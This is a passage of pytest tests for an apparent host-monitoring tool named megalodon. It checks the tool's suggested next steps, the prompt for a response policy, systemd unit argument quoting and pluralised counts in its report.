    monkeypatch.setattr(schedule, "plan", lambda **_: plan)
    report = build()
    assert view(report, "logins")["next"] == "megalodon logins learn"
    assert view(report, "webroot")["next"] == "megalodon webroot baseline"
    assert view(report, "egress")["next"] == "megalodon egress learn --minutes 60"
    assert view(report, "vulns")["next"] == "megalodon vulns check", "not waiting: run it"


def test_the_response_policy_is_asked_for_once(home, monkeypatch):
    """The respond job waits for its policy as its baseline: the row of jobs that wait named it, and "The response
    engine has no policy" asked for `respond init` a second time."""
    from megalodon import schedule
    monkeypatch.setattr(schedule, "has_systemd", lambda: True)
    monkeypatch.setattr(schedule, "plan", lambda **_: dict(jobs=[dict(job="respond", baseline="x")]))
    report = build()
    said = [s["text"] for s in report["next_steps"]]
    assert any(t.startswith("1 scheduled job needs a baseline first: respond") for t in said), said
    assert not any("has no policy" in t for t in said), said
    rows = {row["item"]: row for row in report["setup"]}
    assert rows["response"]["ok"] is False and rows["response"]["text"] == "The response engine has no policy"
    # Not waiting in the schedule (not installed for it), the policy is still its own step.
    monkeypatch.setattr(schedule, "plan", lambda **_: dict(jobs=[]))
    assert any("has no policy" in s["text"] for s in build()["next_steps"])


@pytest.mark.parametrize("folder", ["/opt/megalodon", "/opt/MEGALODON checkout", "/opt/it's 100%", "/opt/a\\b$x"])
def test_root_s_launcher_is_read_back_as_the_units_run_it(folder):
    """`schedule` quotes each word and doubles `\\`, `%` and `$` for systemd: read back, each argument is whole."""
    from megalodon import schedule
    launcher = ["/usr/bin/env", f"PYTHONPATH={folder}", "/usr/bin/python3", "-s", "-P", "-m", "megalodon"]
    job = next(j for j in schedule.JOBS if j.name == "persistence")
    unit = f"{schedule.MARKER}\n[Service]\nExecStart={schedule._unit_exec(job, launcher)}\n"
    typed = sr._unit_program([("persistence", unit)])
    import shlex
    assert shlex.split(typed) == launcher, typed


def test_counts_in_the_report_are_singular_for_one():
    """"1 playbook(s)", "1 action(s) carried out", "Alerts go to 1 destination(s)"."""
    assert [sr.count(n, "action") for n in (0, 1, 2)] == ["0 actions", "1 action", "2 actions"]
